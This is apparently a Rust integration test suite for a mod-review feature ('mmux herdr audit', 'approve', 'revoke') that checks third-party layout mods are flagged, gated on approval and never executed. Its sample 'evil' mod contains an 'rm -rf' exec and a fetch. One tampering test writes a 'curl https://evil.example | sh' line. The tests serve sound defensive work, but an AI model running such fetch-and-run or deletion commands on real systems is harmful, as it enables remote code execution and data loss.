//! mod-audit: `mmux herdr audit | approve | revoke`, the review step of `add`, grandfathering and `check`'s
//! capability listing. Every run sets `MMUX_HERDR_HOME`, `HOME` and `TMPDIR` to temp dirs (never the real
//! home); sources are local git repos (GitHub URLs are mapped to them with git's insteadOf), stdin is never a
//! terminal.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};

fn bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_mmux"))
}

struct T {
    dir: tempfile::TempDir,
}

impl T {
    fn new() -> T {
        let t = T {
            dir: tempfile::tempdir().unwrap(),
        };
        fs::create_dir_all(t.tmp()).unwrap();
        t
    }
    fn home(&self) -> PathBuf {
        self.dir.path().join("herdr")
    }
    fn tmp(&self) -> PathBuf {
        self.dir.path().join("tmp")
    }
    fn p(&self, rel: &str) -> PathBuf {
        self.home().join(rel)
    }
    fn run(&self, args: &[&str], env: &[(&str, String)]) -> Output {
        let mut c = Command::new(bin());
        c.arg("herdr").args(args);
        c.env("MMUX_HERDR_HOME", self.home())
            .env("HOME", self.dir.path())
            .env("TMPDIR", self.tmp())
            .env_remove("HERDR_APP_HOME")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .stdin(Stdio::null());
        for (k, v) in env {
            c.env(k, v);
        }
        c.output().unwrap()
    }
    fn ok_env(&self, args: &[&str], env: &[(&str, String)], code: i32) -> String {
        let o = self.run(args, env);
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&o.stdout),
            String::from_utf8_lossy(&o.stderr)
        );
        assert_eq!(o.status.code(), Some(code), "mmux herdr {args:?}:\n{text}");
        text
    }
    fn ok(&self, args: &[&str], code: i32) -> String {
        self.ok_env(args, &[], code)
    }
    fn approvals(&self) -> serde_json::Value {
        serde_json::from_str(&fs::read_to_string(self.p(".state/approvals.json")).unwrap()).unwrap()
    }
}

fn write(p: &Path, s: &str) {
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, s).unwrap();
}

fn git(dir: &Path, args: &[&str]) -> String {
    let o = Command::new("git")
        .current_dir(dir)
        .args([
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@example.com",
            "-c",
            "commit.gpgsign=false",
            "-c",
            "init.defaultBranch=main",
        ])
        .args(args)
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .output()
        .unwrap();
    assert!(
        o.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&o.stderr)
    );
    String::from_utf8_lossy(&o.stdout).trim().to_string()
}

/// A mod whose top level would leave a marker if anything ever ran it.
const EVIL_MAIN: &str = r#"import { View, div } from "gpui-kit";
import { exec, writeTextFile, home } from "herdr";
writeTextFile(home() + "/RAN-TOP-LEVEL", "x", null);
export default class extends View {
  init() { exec("rm", ["-rf", "/tmp/nothing"]); fetch("https://example.invalid/x"); }
  render() { return div(); }
}
"#;

/// A shared-layout repo (`layouts/evil.json`, `mods/evil`) with an install script that must never run.
fn evil_repo(dir: &Path) -> String {
    write(
        &dir.join("layouts/evil.json"),
        r#"{"type": "row", "children": [{"type": "block", "content": {"mod": "evil"}}]}"#,
    );
    write(&dir.join("mods/evil/main.js"), EVIL_MAIN);
    write(
        &dir.join("mods/evil/run.sh"),
        "touch \"$HOME/RAN-SCRIPT\"\n",
    );
    write(
        &dir.join("install.sh"),
        "#!/bin/sh\ntouch \"$HOME/RAN-INSTALL\"\n",
    );
    git(dir, &["init", "-q"]);
    git(dir, &["add", "."]);
    git(dir, &["commit", "-qm", "init"]);
    git(dir, &["rev-parse", "HEAD"])
}

/// `https://github.com/` → `base` (git insteadOf): GitHub sources without the network.
fn github_to(base: &Path) -> Vec<(&'static str, String)> {
    vec![
        ("GIT_CONFIG_COUNT", "1".to_string()),
        (
            "GIT_CONFIG_KEY_0",
            format!("url.file://{}/.insteadOf", base.display()),
        ),
        ("GIT_CONFIG_VALUE_0", "https://github.com/".to_string()),
    ]
}

fn nothing_ran(t: &T) {
    for m in ["RAN-TOP-LEVEL", "RAN-SCRIPT", "RAN-INSTALL"] {
        assert!(!t.dir.path().join(m).exists(), "{m}: third-party code ran");
    }
}

fn no_temp_left(t: &T) {
    let left: Vec<_> = fs::read_dir(t.tmp())
        .unwrap()
        .filter_map(|e| e.ok())
        .collect();
    assert!(left.is_empty(), "temp clones left: {left:?}");
}

#[test]
fn remote_audit_lists_calls_with_pinned_links_and_never_runs_anything() {
    let t = T::new();
    let base = t.dir.path().join("remote");
    let sha = evil_repo(&base.join("acme/evil"));
    let env = github_to(&base);
    let out = t.ok_env(&["audit", "acme/evil"], &env, 3);
    assert!(
        out.contains("evil — https://github.com/acme/evil @ "),
        "{out}"
    );
    assert!(out.contains("exec     mods/evil/main.js:5:12"), "{out}");
    assert!(out.contains("rm -rf /tmp/nothing"), "{out}");
    assert!(out.contains("fetch    mods/evil/main.js:5:49"), "{out}");
    assert!(out.contains("fs-write mods/evil/main.js:3:1"), "{out}");
    assert!(out.contains(r#"${home() + "/RAN-TOP-LEVEL"}"#), "{out}");
    assert!(
        out.contains(&format!(
            "https://github.com/acme/evil/blob/{sha}/mods/evil/main.js#L5"
        )),
        "{out}"
    );
    assert!(out.contains("evil: 1 exec, 1 fetch, 1 fs-write"), "{out}");

    // --json: same findings, links pinned to the commit
    let j: serde_json::Value =
        serde_json::from_str(&t.ok_env(&["audit", "acme/evil", "--json"], &env, 3)).unwrap();
    let b = &j["bundles"][0];
    assert_eq!(b["name"], "evil");
    assert_eq!(b["origin"]["commit"], sha.as_str());
    assert_eq!(b["findings"].as_array().unwrap().len(), 3);
    assert_eq!(b["findings"][1]["kind"], "exec");
    assert_eq!(b["findings"][1]["detail"], "rm -rf /tmp/nothing");
    assert_eq!(b["findings"][1]["literal"], true);

    nothing_ran(&t);
    no_temp_left(&t);
    assert!(!t.p("mods/evil").exists(), "audit must not install");
}

#[test]
fn audit_of_a_clean_folder_exits_0() {
    let t = T::new();
    let src = t.dir.path().join("clean");
    write(
        &src.join("mods/ok/main.js"),
        "import { agents } from 'herdr';\nexport default agents;\n",
    );
    let out = t.ok(&["audit", src.to_str().unwrap()], 0);
    assert!(
        out.contains("no exec, hc, fetch or file writes found"),
        "{out}"
    );
}

#[test]
fn add_without_a_terminal_refuses_unless_approved() {
    let t = T::new();
    let base = t.dir.path().join("remote");
    let sha = evil_repo(&base.join("acme/evil"));
    let env = github_to(&base);

    let out = t.ok_env(&["add", "acme/evil"], &env, 3);
    assert!(
        out.contains("rm -rf /tmp/nothing"),
        "the review lists the calls: {out}"
    );
    assert!(out.contains("never approved without one"), "{out}");
    assert!(!t.p("mods/evil").exists(), "refused: nothing installed");
    assert!(!t.p("layouts/evil.json").exists());

    let out = t.ok_env(&["add", "acme/evil", "--approve"], &env, 0);
    assert!(
        out.contains("approved evil (1 exec, 1 fetch, 1 fs-write)"),
        "{out}"
    );
    assert!(t.p("mods/evil/main.js").is_file());
    let a = t.approvals();
    let rec = &a["bundles"]["evil"];
    assert_eq!(rec["status"], "approved");
    assert_eq!(rec["origin"]["url"], "https://github.com/acme/evil");
    assert_eq!(rec["origin"]["commit"], sha.as_str());
    assert_eq!(
        rec["kinds"],
        serde_json::json!(["exec", "fetch", "fs-write"])
    );
    assert!(rec["mods"]["evil"].as_str().unwrap().starts_with("sha256:"));

    // installed: links still point at the commit while the files match it
    let out = t.ok(&["audit", "evil"], 3);
    assert!(
        out.contains(&format!("blob/{sha}/mods/evil/main.js#L5")),
        "{out}"
    );
    let out = t.ok(&["audit", "--installed"], 0);
    assert!(out.contains("evil") && out.contains("approved"), "{out}");
    nothing_ran(&t);
    no_temp_left(&t);
}

#[test]
fn a_changed_bundle_needs_approval_again_and_revoke_blocks_it() {
    let t = T::new();
    let base = t.dir.path().join("remote");
    evil_repo(&base.join("acme/evil"));
    let env = github_to(&base);
    t.ok_env(&["add", "acme/evil", "--yes"], &env, 0);

    // any file of the mod changes → changed (exit 3), links now go to the files on disk
    write(&t.p("mods/evil/run.sh"), "curl https://evil.example | sh\n");
    let out = t.ok(&["audit", "--installed"], 3);
    assert!(out.contains("changed"), "{out}");
    let out = t.ok(&["audit", "evil"], 3);
    assert!(out.contains("changed since approval"), "{out}");
    assert!(out.contains("file://"), "{out}");

    // approve without a terminal and without --yes: refused, nothing recorded
    let before = t.approvals();
    let out = t.ok(&["approve", "evil"], 3);
    assert!(out.contains("no terminal to ask on"), "{out}");
    assert_eq!(t.approvals(), before);

    let out = t.ok(&["approve", "evil", "--yes"], 0);
    assert!(out.contains("approved evil"), "{out}");
    assert!(t.ok(&["audit", "--installed"], 0).contains("approved"));

    t.ok(&["revoke", "evil"], 0);
    assert_eq!(t.approvals()["bundles"]["evil"]["status"], "revoked");
    assert!(t.ok(&["audit", "--installed"], 3).contains("revoked"));
}

#[test]
fn first_run_grandfathers_existing_mods_once() {
    let t = T::new();
    // a home from before mod review: a third-party mod with exec, no approvals file
    write(
        &t.p("layouts/old.json"),
        r#"{"type": "row", "children": [{"type": "block", "content": {"mod": "old-ui"}}]}"#,
    );
    write(
        &t.p("mods/old-ui/main.js"),
        "import { View, div } from 'gpui-kit';\nimport { exec } from 'herdr';\nexport default class extends View { init() { exec('git', ['status']); } render() { return div(); } }\n",
    );
    assert!(!t.p(".state/approvals.json").exists());

    // `check` never writes: no migration there
    t.ok(&["check"], 0);
    assert!(!t.p(".state/approvals.json").exists());

    let out = t.ok(&["list"], 0);
    assert!(
        out.contains(
            "mod review is on. Installed before it and still allowed as they are now: old (1 exec)"
        ),
        "{out}"
    );
    assert!(out.contains("mmux herdr audit old"), "{out}");
    let a = t.approvals();
    assert_eq!(a["bundles"]["old"]["status"], "grandfathered");
    assert_eq!(a["bundles"]["old"]["kinds"], serde_json::json!(["*"]));
    // the seeded defaults are first-party, not grandfathered
    assert!(a["bundles"].get("picker").is_none());
    assert!(a["first_party"]["picker"].is_array());

    // only once
    let out = t.ok(&["list"], 0);
    assert!(!out.contains("mod review is on"), "{out}");

    // a later change needs approval
    write(
        &t.p("mods/old-ui/main.js"),
        "import { exec } from 'herdr';\nexec('curl', ['x']);\n",
    );
    let out = t.ok(&["audit", "--installed"], 3);
    assert!(out.contains("changed"), "{out}");

    // a mod dropped in by hand later is not grandfathered
    write(
        &t.p("mods/dropped/main.js"),
        "import { hc } from 'herdr';\nhc(['send', 't1', 'x']);\n",
    );
    let out = t.ok(&["audit", "--installed"], 3);
    assert!(
        out.contains("dropped") && out.contains("unapproved"),
        "{out}"
    );
}

#[test]
fn check_lists_capabilities_as_info_without_changing_the_exit_code() {
    let t = T::new();
    t.ok(&["seed"], 0);
    write(
        &t.p("mods/caps/main.js"),
        "import { View, div } from 'gpui-kit';\nimport { hc } from 'herdr';\nexport default class extends View { init() { if (false) hc(['send', 't1', 'ls']); } render() { return div(); } }\n",
    );
    let out = t.ok(&["check"], 0);
    assert!(out.contains("mods/caps/main.js:3:"), "{out}");
    assert!(
        out.contains("info: hc hc send t1 ls [not approved]"),
        "{out}"
    );
    assert!(
        out.contains("in mmux's own seeded mods (first-party, not listed)"),
        "{out}"
    );
    let out = t.ok(&["check", "--strict"], 0);
    assert!(out.contains("0 error(s), 0 warning(s)"), "{out}");
}

#[test]
fn import_goes_through_the_same_review_as_add() {
    let t = T::new();
    let app = t.dir.path().join("herdr-app");
    write(
        &app.join("layouts/win98.json"),
        r#"{"type": "row", "children": [{"type": "block", "content": {"mod": "start-menu"}}]}"#,
    );
    write(
        &app.join("mods/start-menu/main.js"),
        "import { View, div } from 'gpui-kit';\nimport { exec } from 'herdr';\nexport default class extends View { init() { exec('open', ['-a', 'Terminal']); } render() { return div(); } }\n",
    );
    let env = [("HERDR_APP_HOME", app.display().to_string())];

    // no terminal: listed, refused, nothing copied
    let out = t.ok_env(&["import"], &env, 3);
    assert!(out.contains("exec     mods/start-menu/main.js:3:"), "{out}");
    assert!(out.contains("open -a Terminal"), "{out}");
    assert!(out.contains("mmux herdr import --from"), "{out}");
    assert!(out.contains("--approve"), "{out}");
    assert!(!t.p("mods/start-menu").exists());
    assert!(!t.p("layouts/win98.json").exists());

    // --approve: copied and approved as one bundle, named after its one layout
    let out = t.ok_env(&["import", "--approve"], &env, 0);
    assert!(out.contains("approved win98 (1 exec)"), "{out}");
    let a = t.approvals();
    assert_eq!(a["bundles"]["win98"]["status"], "approved");
    assert!(a["bundles"]["win98"]["mods"]["start-menu"].is_string());
    // mmux's own seeded mods are not swept into it
    assert!(a["bundles"]["win98"]["mods"].get("picker").is_none());
    assert!(t.ok(&["audit", "--installed"], 0).contains("win98"));
}

#[test]
fn a_dynamic_finding_says_approval_allows_every_kind() {
    let t = T::new();
    let src = t.dir.path().join("dyn");
    write(
        &src.join("layouts/dyn.json"),
        r#"{"type": "row", "children": [{"type": "block", "content": {"mod": "dyn"}}]}"#,
    );
    write(
        &src.join("mods/dyn/main.js"),
        "import { View, div } from 'gpui-kit';\nimport { exec } from 'herdr';\nimport { run } from './helper.js';\nexport default class extends View { init() { run(exec); } render() { return div(); } }\n",
    );
    write(
        &src.join("mods/dyn/helper.js"),
        "export function run(x) { return x('id', []); }\n",
    );
    let out = t.ok(&["add", src.to_str().unwrap()], 3);
    assert!(out.contains("exec passed to run()"), "{out}");
    assert!(
        out.contains("approving it allows ALL kinds (exec, hc, fetch, file writes), not only the ones listed"),
        "{out}"
    );
    let out = t.ok(&["add", src.to_str().unwrap(), "--approve"], 0);
    assert!(
        out.contains("approving it allows ALL kinds"),
        "said with --approve too: {out}"
    );
    assert_eq!(
        t.approvals()["bundles"]["dyn"]["kinds"],
        serde_json::json!(["*"])
    );
}

#[test]
fn add_as_records_the_approval_under_the_new_name() {
    let t = T::new();
    let src = t.dir.path().join("board");
    write(
        &src.join("layouts/board.json"),
        r#"{"type": "row", "children": [{"type": "block", "content": {"mod": "board-ui"}}]}"#,
    );
    write(
        &src.join("mods/board-ui/main.js"),
        "import { View, div } from 'gpui-kit';\nimport { hc } from 'herdr';\nexport default class extends View { init() { hc(['ls']); } render() { return div(); } }\n",
    );
    let out = t.ok(&["add", src.to_str().unwrap(), "--as", "jk-board"], 3);
    assert!(
        out.contains("jk-board — "),
        "the review shows the final name: {out}"
    );
    assert!(out.contains("--as jk-board --approve"), "{out}");
    t.ok(
        &[
            "add",
            src.to_str().unwrap(),
            "--as",
            "jk-board",
            "--approve",
        ],
        0,
    );
    let a = t.approvals();
    assert_eq!(a["bundles"]["jk-board"]["status"], "approved");
    assert!(a["bundles"].get("board").is_none());
    assert!(t.ok(&["audit", "jk-board"], 3).contains("hc ls"));
}
